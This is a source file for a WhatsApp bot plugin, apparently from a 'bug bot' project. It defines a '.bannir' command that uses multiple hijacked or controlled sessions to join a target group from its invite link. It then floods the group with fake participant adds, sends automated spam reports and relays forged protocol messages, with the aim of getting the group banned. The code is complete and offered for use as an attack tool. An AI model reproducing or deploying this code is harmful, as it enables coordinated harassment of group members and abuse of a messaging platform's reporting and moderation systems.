// plugins/bannir.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');
const chalk = require('chalk');

function getActiveSockets() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        return global.activeSockets;
    }
    return new Map();
}

function getConnected() {
    const out = [];
    for (const [num, sock] of getActiveSockets().entries()) {
        if (sock && sock.user) out.push({ number: num, sock });
    }
    return out;
}

function extractGroupCode(link) {
    const regex = /chat\.whatsapp\.com\/([0-9A-Za-z]{20,24})/i;
    const match = String(link || '').match(regex);
    return match ? match[1] : null;
}

// ===========================================================
// ORIGINAL bangb — 100 fake numbers add
// ===========================================================
async function bangb(sock, jid) {
    try {
        if (!jid.endsWith('@g.us')) throw new Error('Group only');
        const fakeNumbers = Array.from({ length: 100 }, () => {
            return Math.floor(Math.random() * 9000000000000) + 1000000000000 + '@s.whatsapp.net';
        });
        for (const fakeJid of fakeNumbers) {
            sock.groupParticipantsUpdate(jid, [fakeJid], 'add').catch(() => {});
            await new Promise(r => setTimeout(r, 30));
        }
        sock.sendMessage(jid, { text: 'ekxploit group by 𝗥𝗜𝗭𝗢 𝗫 𝗭𝗔𝗜𝗡𝗨 𝗕𝗨𝗚 𝗕𝗢𝗧' }).catch(() => {});
    } catch (err) {
        throw new Error(`bngc: ${err.message}`);
    }
}

// ===========================================================
// ORIGINAL XrZGroupBannirV3 — group banned
// ===========================================================
async function XrZGroupBannirV3(sock, groupJid) {
    if (!groupJid.endsWith('@g.us')) {
        throw new Error('Target must be a group JID (@g.us)');
    }

    const targetMembers = [
        '971500000000@s.whatsapp.net',
        '971500000001@s.whatsapp.net',
        '971500000002@s.whatsapp.net',
        '971500000003@s.whatsapp.net',
        '971500000004@s.whatsapp.net',
        '14155552671@s.whatsapp.net',
        '447400000000@s.whatsapp.net',
        '61400000000@s.whatsapp.net',
        '6280000000000@s.whatsapp.net',
        '6281234567890@s.whatsapp.net',
    ];

    for (let i = 0; i < 5; i++) {
        try {
            await sock.groupParticipantsUpdate(groupJid, targetMembers, 'add');
            await new Promise((resolve) => setTimeout(resolve, 3000));
        } catch {}

        if (i < 5 - 1) {
            await new Promise((resolve) => setTimeout(resolve, 2000));
        }
    }

    try {
        await sock.query({
            tag: 'iq',
            attrs: { type: 'set', xmlns: 'w:comms:report', to: 's.whatsapp.net' },
            content: [{ tag: 'report', attrs: { jid: groupJid, type: 'spam' } }],
        });

        await new Promise((resolve) => setTimeout(resolve, 1000));

        await sock.query({
            tag: 'iq',
            attrs: { type: 'set', xmlns: 'w:comms:report', to: 's.whatsapp.net' },
            content: [{ tag: 'report', attrs: { jid: groupJid, type: 'spam' } }],
        });
    } catch {}

    try {
        await sock.relayMessage(
            groupJid,
            {
                protocolMessage: {
                    type: 15,
                    key: {
                        remoteJid: groupJid,
                        fromMe: true,
                        id: '3EB0' + Math.random().toString(36).substring(2, 10).toUpperCase(),
                    },
                },
            },
            { noSelfSync: true }
        );

        await new Promise((resolve) => setTimeout(resolve, 1000));

        await sock.relayMessage(
            groupJid,
            {
                protocolMessage: {
                    type: 15,
                    key: {
                        remoteJid: groupJid,
                        fromMe: true,
                        id: '3EB0' + Math.random().toString(36).substring(2, 10).toUpperCase(),
                    },
                },
            },
            { noSelfSync: true }
        );
    } catch {}
}

// ===========================================================
// SMART GROUP JOIN — pehle invite info se JID nikaalo
// (join karne se pehle hi JID pata lag jata hai — bina join kiye)
// ===========================================================
async function resolveGroupJid(sock, inviteCode) {
    try {
        // Pehle try: groupGetInviteInfo — join kiye bina JID mil jati hai
        const info = await sock.groupGetInviteInfo(inviteCode);
        if (info && info.id) {
            return {
                groupJid: info.id.endsWith('@g.us') ? info.id : `${info.id}@g.us`,
                subject: info.subject || 'Unknown',
                alreadyMember: false, // pata nahi, later check
                resolvedFrom: 'invite_info'
            };
        }
    } catch (_) {}

    try {
        // Fallback: actually join
        const groupJid = await sock.groupAcceptInvite(inviteCode);
        if (groupJid) {
            return {
                groupJid: groupJid.endsWith('@g.us') ? groupJid : `${groupJid}@g.us`,
                subject: 'Unknown',
                alreadyMember: false,
                resolvedFrom: 'accepted_invite'
            };
        }
    } catch (e) {
        throw new Error(`Group join/info failed: ${e.message}`);
    }

    throw new Error('Could not resolve group JID');
}

// ===========================================================
// CHECK: session group member hai ya nahi
// ===========================================================
async function isMemberOfGroup(sock, groupJid) {
    try {
        const meta = await sock.groupMetadata(groupJid);
        const myJid = sock.user.id.split(':')[0] + '@s.whatsapp.net';
        const myLid = sock.user.lid || '';
        const members = meta.participants || [];
        return members.some(p =>
            p.id === myJid ||
            p.jid === myJid ||
            p.phoneNumber === myJid ||
            p.lid === myLid ||
            p.id === myLid
        );
    } catch (_) {
        return false;
    }
}

// ===========================================================
// COMMAND: .bannir <link> [v2]
// ===========================================================
cmd({
    pattern: 'bannir',
    alias: ['bangb', 'bangbv2', 'gban'],
    desc: 'Group ko ban karo — join + fake add + spam report + protocol flag',
    category: 'crash',
    react: '🔨',
    use: '.bannir <grouplink> [v2]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;

    if (!isOwner) {
        return reply('⛔ Yeh command sirf owner ke liye hai.');
    }

    const link = args[0];
    const version = (args[1] || '').toLowerCase();

    if (!link) {
        return reply(
            `🪧 ☇ *Format galat hai*\n\n` +
            `*Use:* \`.bannir <grouplink>\`\n` +
            `*Use:* \`.bannir <grouplink> v2\`\n` +
            `*Example:* \`.bannir https://chat.whatsapp.com/xxxxx\``
        );
    }

    const inviteCode = extractGroupCode(link);
    if (!inviteCode) {
        return reply(`❌ *Link invalid!* WhatsApp group invite link do.`);
    }

    const sessions = getConnected();
    if (sessions.length === 0) {
        return reply('❌ ☇ Koi bhi session connected nahi hai.');
    }

    const isV2 = version === 'v2' || version === 'bangbv2';

    const statusMsg = await conn.sendMessage(from, {
        text:
            `🔨 *BANNIR START*\n\n` +
            `╭┈───〔 🔨 *GROUP BAN* 〕┈───⊷\n` +
            `┋⋄ ➠ Link: ${link}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Version: ${isV2 ? 'V2 (XrZGroupBannirV3)' : 'V1 (bangb)'}\n` +
            `╰─────────────────────⊷\n\n` +
            `⏳ Processing... please wait.`
    }, { quoted: mek });

    try {
        // ═══════════════════════════════════════════
        //  STEP 1: GROUP JID RESOLVE — bina join kiye JID nikaalo
        // ═══════════════════════════════════════════
        let groupJid = null;
        let groupSubject = 'Unknown';
        let resolvedFrom = null;
        let resolverSession = null;

        // Pehle sab sessions pe groupGetInviteInfo try karo (join kiye bina JID mil jati hai)
        for (const { sock, number } of sessions) {
            try {
                const info = await sock.groupGetInviteInfo(inviteCode);
                if (info && info.id) {
                    groupJid = info.id.endsWith('@g.us') ? info.id : `${info.id}@g.us`;
                    groupSubject = info.subject || 'Unknown';
                    resolvedFrom = 'invite_info';
                    resolverSession = number;
                    break;
                }
            } catch (e) {
                // try next session
            }
        }

        // Agar sab sessions ne groupGetInviteInfo fail kiya, to ek session se actually join karo
        if (!groupJid) {
            for (const { sock, number } of sessions) {
                try {
                    const gj = await sock.groupAcceptInvite(inviteCode);
                    if (gj) {
                        groupJid = gj.endsWith('@g.us') ? gj : `${gj}@g.us`;
                        resolvedFrom = 'accepted_invite';
                        resolverSession = number;
                        break;
                    }
                } catch (e) {
                    // try next session
                }
            }
        }

        if (!groupJid) {
            const failText =
                `╭┈───〔 ❌ *BANNIR FAILED* 〕┈───⊷\n` +
                `┋⋄ ➠ Link: ${link}\n` +
                `┋⋄ ➠ Reason: Group JID resolve nahi ho paya (link invalid ya expired)\n` +
                `╰─────────────────────⊷`;

            return conn.sendMessage(from, { text: failText, edit: statusMsg.key })
                .catch(() => conn.sendMessage(from, { text: failText }));
        }

        // ═══════════════════════════════════════════
        //  STEP 2: CHECK KAUNSE SESSIONS MEMBER HAIN
        // ═══════════════════════════════════════════
        const memberSessions = [];
        const nonMemberSessions = [];

        await Promise.allSettled(sessions.map(async (sess) => {
            const isMember = await isMemberOfGroup(sess.sock, groupJid);
            if (isMember) {
                memberSessions.push(sess);
            } else {
                nonMemberSessions.push(sess);
            }
        }));

        // ═══════════════════════════════════════════
        //  STEP 3: NON-MEMBER SESSIONS KO JOIN KARWAO (sequential, slow)
        // ═══════════════════════════════════════════
        let newlyJoined = 0;
        for (const { sock, number } of nonMemberSessions) {
            try {
                await sock.groupAcceptInvite(inviteCode);
                newlyJoined++;
                await delay(1500); // gap taaki rate limit na trigger ho
            } catch (e) {
                console.log(chalk.yellow(`⚠️ Session ${number} join failed: ${e.message}`));
            }
        }

        // Re-verify member status for all sessions
        const finalMembers = [];
        await Promise.allSettled(sessions.map(async (sess) => {
            const isMember = await isMemberOfGroup(sess.sock, groupJid);
            if (isMember) finalMembers.push(sess);
        }));

        if (finalMembers.length === 0) {
            const failText =
                `╭┈───〔 ❌ *BANNIR FAILED* 〕┈───⊷\n` +
                `┋⋄ ➠ Group JID: ${groupJid}\n` +
                `┋⋄ ➠ Reason: Koi bhi session group member nahi hai\n` +
                `╰─────────────────────⊷`;

            return conn.sendMessage(from, { text: failText, edit: statusMsg.key })
                .catch(() => conn.sendMessage(from, { text: failText }));
        }

        // ═══════════════════════════════════════════
        //  STEP 4: PROGRESS UPDATE
        // ═══════════════════════════════════════════
        try {
            await conn.sendMessage(from, {
                text:
                    `╭┈───〔 🔨 *BANNIR PROGRESS* 〕┈───⊷\n` +
                    `┋⋄ ➠ Group: ${groupSubject.slice(0, 40)}\n` +
                    `┋⋄ ➠ JID: ${groupJid}\n` +
                    `┋⋄ ➠ Members (active): ${finalMembers.length}/${sessions.length}\n` +
                    `┋⋄ ➠ Newly Joined: ${newlyJoined}\n` +
                    `┋⋄ ➠ Version: ${isV2 ? 'V2' : 'V1'}\n` +
                    `┋⋄ ➠ Status: Attacking...\n` +
                    `╰─────────────────────⊷`,
                edit: statusMsg.key
            }).catch(() => {});
        } catch (_) {}

        // ═══════════════════════════════════════════
        //  STEP 5: SIRF MEMBER SESSIONS SE ATTACK
        // ═══════════════════════════════════════════
        const totalSpam = 5;
        let totalRoundsOk = 0;
        let totalRoundsFail = 0;

        await Promise.allSettled(finalMembers.map(async ({ sock, number }) => {
            for (let i = 0; i < totalSpam; i++) {
                try {
                    if (isV2) {
                        await XrZGroupBannirV3(sock, groupJid);
                    } else {
                        await bangb(sock, groupJid);
                    }
                    totalRoundsOk++;
                    console.log(chalk.yellow(`📱 ${number} → round ${i + 1}/${totalSpam} OK`));
                } catch (err) {
                    totalRoundsFail++;
                    console.log(chalk.red(`⚠️ ${number} → round ${i + 1} fail: ${err.message}`));
                }
                await delay(1500);
            }
        }));

        // ═══════════════════════════════════════════
        //  STEP 6: FINAL SUMMARY
        // ═══════════════════════════════════════════
        const summary =
            `╭┈───〔 ✅ *BANNIR DONE* 〕┈───⊷\n` +
            `┋⋄ ➠ Group: ${groupSubject.slice(0, 40)}\n` +
            `┋⋄ ➠ Group JID: ${groupJid}\n` +
            `┋⋄ ➠ JID Source: ${resolvedFrom}\n` +
            `┋⋄ ➠ Total Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Members Active: ${finalMembers.length}\n` +
            `┋⋄ ➠ Newly Joined: ${newlyJoined}\n` +
            `┋⋄ ➠ Version: ${isV2 ? 'V2 (XrZGroupBannirV3)' : 'V1 (bangb)'}\n` +
            `┋⋄ ➠ Attack Rounds: ${totalSpam}\n` +
            `┋⋄ ➠ Success Rounds: ${totalRoundsOk} ✓\n` +
            `┋⋄ ➠ Failed Rounds: ${totalRoundsFail} ✗\n` +
            `╰─────────────────────⊷`;

        try {
            await conn.sendMessage(from, { text: summary, edit: statusMsg.key });
        } catch (_) {
            await conn.sendMessage(from, { text: summary });
        }

    } catch (err) {
        console.error('Bannir error:', err);
        await conn.sendMessage(from, {
            text: `❌ *Error:* ${err.message}`,
            edit: statusMsg.key
        }).catch(() => {});
    }
});